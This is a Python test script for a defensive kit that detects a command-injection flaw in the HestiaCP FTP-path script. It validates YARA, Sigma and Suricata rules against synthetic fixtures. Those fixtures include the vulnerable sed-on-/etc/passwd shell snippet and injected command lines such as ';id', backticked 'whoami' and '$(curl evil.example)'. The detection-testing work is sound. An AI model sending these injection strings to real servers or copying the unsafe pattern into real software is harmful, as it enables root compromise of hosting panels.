#!/usr/bin/env python3
"""test_kit.py - test the YARA rule and Sigma rules in this kit against fixtures.

Creates synthetic samples that contain (or do not contain) the vulnerable and the
patched code patterns, runs the YARA rule over them, and validates + exercises the
Sigma rule logic against synthetic log events. Defensive test only: the "vulnerable"
fixtures are inert shell-source strings copied from the public upstream source for
pattern-matching purposes; nothing here is executed.

Usage: python tests/test_kit.py
Exit code 0 = all tests pass, 1 = failure.
"""

import os
import re
import sys
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
KIT = os.path.dirname(HERE)
DETECTION = os.path.join(KIT, "detection")

import yara  # noqa: E402
import yaml  # noqa: E402

PASS, FAIL = [], []


def check(name, cond, detail=""):
    (PASS if cond else FAIL).append(name)
    print(f"  [{'PASS' if cond else 'FAIL'}] {name}{(' - ' + detail) if detail and not cond else ''}")


# ---------------------------------------------------------------- YARA fixtures
# Snippets below are inert text taken from the public upstream repo
# (bin/v-change-web-domain-ftp-path @ 1.10.5, and the fix commit cd8970d) so the
# rule can be validated. They are data, never executed.
VULN_SNIPPET = r'''
ftp_path_a=$(readlink -f "$HOMEDIR/$user/web/$domain/$ftp_path")
if [ -z "$(echo $ftp_path_a | grep $HOMEDIR/$user/web/$domain)" ]; then
	echo "Error: absolute path $ftp_path_a is invalid"
	exit "$E_INVALID"
fi
str=$(echo $FTP_USER | tr ':' '\n' | grep -n '' | grep ":$ftp_user$" | cut -f 1 -d:)
sed -i "$str s%$old_path%$ftp_path_a%g" /etc/passwd
'''

FIXED_SNIPPET = r'''
if ! usermod -d "$ftp_path_a" -- "$ftp_user"; then
	echo "Error: could not change home directory for $ftp_user"
	exit "$E_INVALID"
fi
ftp_path_r="${ftp_path_a#"$base"}"
'''

UNRELATED_SNIPPET = "sed -i 's/foo/bar/g' /etc/hosts\nusermod -d /srv/x -- someone\n"


def test_yara():
    print("\n== YARA tests ==")
    rule_path = os.path.join(DETECTION, "hestiacp_ftp_path_injection.yar")
    check("yara rule file exists", os.path.isfile(rule_path))
    try:
        rules = yara.compile(filepath=rule_path)
        check("yara rule compiles", True)
    except Exception as e:
        check("yara rule compiles", False, str(e))
        return

    with tempfile.TemporaryDirectory() as td:
        vuln = os.path.join(td, "v-change-web-domain-ftp-path.vuln")
        fixed = os.path.join(td, "v-change-web-domain-ftp-path.fixed")
        other = os.path.join(td, "some-other-script")
        for path, body in ((vuln, "#!/bin/bash\n# info: change path for ftp user.\n# v-change-web-domain-ftp-path\n" + VULN_SNIPPET),
                           (fixed, "#!/bin/bash\n# v-change-web-domain-ftp-path\n" + FIXED_SNIPPET),
                           (other, UNRELATED_SNIPPET)):
            with open(path, "w") as f:
                f.write(body)

        m = rules.match(vuln)
        names = {x.rule for x in m}
        check("vulnerable fixture -> unsafe_sed rule fires", "hestiacp_v_change_web_domain_ftp_path_unsafe_sed_passwd" in names, str(names))
        check("vulnerable fixture -> patched rule does NOT fire", "hestiacp_v_change_web_domain_ftp_path_patched" not in names)

        m2 = rules.match(fixed)
        names2 = {x.rule for x in m2}
        check("fixed fixture -> patched rule fires", "hestiacp_v_change_web_domain_ftp_path_patched" in names2, str(names2))
        check("fixed fixture -> unsafe_sed rule does NOT fire", "hestiacp_v_change_web_domain_ftp_path_unsafe_sed_passwd" not in names2)

        m3 = rules.match(other)
        check("unrelated fixture -> no rule fires", len(m3) == 0, str([x.rule for x in m3]))

        # Whole real upstream 1.10.5 script, if present on this machine, should match the vuln rule.
        real = "/usr/local/hestia/bin/v-change-web-domain-ftp-path"
        if os.path.isfile(real):
            mr = rules.match(real)
            print(f"  (note) real script {real} found; rules fired: {sorted(x.rule for x in mr)}")
        else:
            print("  (note) no real HestiaCP install on this machine; fixture-based checks only")


# ---------------------------------------------------------------- Sigma tests
def sigma_matches(rule, event):
    """Minimal Sigma condition evaluator for the subset used in this kit:
    'selection and filter' with |contains modifiers over dict-style events."""
    cond = rule["detection"]["condition"]
    groups = dict(re.findall(r"(\w+):", cond) and [(g, g) for g in re.findall(r"\b(\w+)\b", cond)])
    ok = True
    for gname in re.findall(r"\b([a-z_]\w*)\b", cond):
        if gname not in rule["detection"] or gname in ("and", "or", "not"):
            continue
        group = rule["detection"][gname]
        group_hit = False
        for field, patterns in group.items():
            fname, _, mod = field.partition("|")
            patterns = patterns if isinstance(patterns, list) else [patterns]
            val = str(event.get(fname, ""))
            for pat in patterns:
                if mod == "contains":
                    if pat in val:
                        group_hit = True
                        break
                elif mod == "endswith":
                    if val.endswith(pat):
                        group_hit = True
                        break
                else:
                    if val == pat:
                        group_hit = True
                        break
            if group_hit:
                break
        if not group_hit:
            ok = False
            break
    return ok


def test_sigma():
    print("\n== Sigma tests ==")
    files = [f for f in os.listdir(DETECTION) if f.endswith(".yml")]
    check("two sigma rule files present", len(files) == 2, str(files))
    rules = {}
    for f in files:
        with open(os.path.join(DETECTION, f)) as fh:
            rules[f] = yaml.safe_load(fh)
        check(f"{f}: valid YAML + required fields", all(k in rules[f] for k in ("title", "id", "detection", "logsource")))
        check(f"{f}: condition references defined detection groups",
              all(g in rules[f]["detection"] for g in re.findall(r"\b([a-z_]+)\b", rules[f]["detection"]["condition"]) if g not in ("and", "or", "not")))
        check(f"{f}: id is a plausible uuid", re.fullmatch(r"[0-9a-f-]{36}", rules[f]["id"]) is not None)

    audit = next(rules[f] for f in files if "audit" in f)
    events_true = [
        {"CommandLine": "/usr/local/hestia/bin/v-change-web-domain-ftp-path user dom user_ftp /public_html;id"},
        {"CommandLine": "v-change-web-domain-ftp-path user dom user_ftp $(curl evil.example)"},
        {"CommandLine": "v-change-web-domain-ftp-path user dom user_ftp `whoami`"},
    ]
    events_false = [
        {"CommandLine": "/usr/local/hestia/bin/v-change-web-domain-ftp-path user dom user_ftp /public_html"},
        {"CommandLine": "v-add-web-domain user dom"},
        {"CommandLine": "grep v-change-web-domain-ftp-path /var/log/hestic/log"},
    ]
    hits = sum(sigma_matches(audit, e) for e in events_true)
    check("audit rule: all 3 metacharacter fixtures match", hits == 3, f"{hits}/3")
    fhits = sum(sigma_matches(audit, e) for e in events_false)
    check("audit rule: 0 benign fixtures match (incl. plain grep of the script name)", fhits == 0, f"{fhits} matched")

    sedrule = next(rules[f] for f in files if "sed_root" in f)
    sed_true = [
        {"ParentCommandLine": "/bin/bash /usr/local/hestia/bin/v-change-web-domain-ftp-path u d f /p;id",
         "Image": "/usr/bin/sed", "CommandLine": "sed -i s%a%b%g /etc/passwd $(id)"},
        {"ParentCommandLine": "/usr/local/hestia/bin/v-change-web-domain-ftp-path u d f p",
         "Image": "/usr/bin/curl", "CommandLine": "curl http://evil.example -o /tmp/x; echo done"},
    ]
    sed_false = [
        {"ParentCommandLine": "/bin/bash /usr/local/hestia/bin/v-change-web-domain-ftp-path u d f /public_html",
         "Image": "/usr/bin/sed", "CommandLine": "sed -i s%old%/new%g /etc/passwd"},
        {"ParentCommandLine": "/usr/sbin/cron", "Image": "/usr/bin/sed", "CommandLine": "sed -i s%a%b%g /etc/hosts; echo x"},
    ]
    shits = sum(sigma_matches(sedrule, e) for e in sed_true)
    check("sed-child rule: both behavioural fixtures match", shits == 2, f"{shits}/2")
    sfh = sum(sigma_matches(sedrule, e) for e in sed_false)
    check("sed-child rule: benign fixtures do not match", sfh == 0, f"{sfh} matched")


def test_suricata():
    print("\n== Suricata rule syntax (basic) ==")
    path = os.path.join(DETECTION, "hestiacp_panel_exposure.rules")
    content = open(path).read().strip()
    lines = [l for l in content.splitlines() if l.strip()]
    check("rule file has >=1 rule", len(lines) >= 1)
    for i, line in enumerate(lines, 1):
        check(f"rule {i}: starts with 'alert'", line.startswith("alert "))
        check(f"rule {i}: has sid", re.search(r"\bsid:\d+;", line) is not None)
        check(f"rule {i}: has msg", 'msg:"' in line)
        check(f"rule {i}: balanced quotes", line.count('"') % 2 == 0)


if __name__ == "__main__":
    test_yara()
    test_sigma()
    test_suricata()
    print(f"\n{len(PASS)} passed, {len(FAIL)} failed")
    if FAIL:
        print("FAILED:", FAIL)
    sys.exit(1 if FAIL else 0)
